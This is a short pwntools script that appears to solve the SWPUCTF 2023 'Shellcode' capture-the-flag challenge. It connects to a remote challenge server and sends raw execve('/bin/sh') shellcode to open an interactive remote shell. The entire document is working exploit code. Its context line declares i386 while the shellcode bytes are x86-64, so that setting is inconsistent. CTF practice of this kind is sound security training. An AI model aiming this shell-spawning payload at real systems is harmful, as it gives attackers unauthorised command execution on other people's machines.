from pwn import *
context(os = 'linux', arch = 'i386', log_level = 'debug')
p = remote("node4.anna.nssctf.cn", 21749)
elf = ELF(r"E:\ctf\pwn\[SWPUCTF 2023 秋季新生赛]Shellcode\shellcode")
payload = "\x31\xF6\x48\xBB\x2F\x62\x69\x6E\x2F\x2F\x73\x68\x56\x53\x54\x5F\x6A\x3B\x58\x31\xD2\x0F\x05"
p.send(payload)
p.interactive()
pause()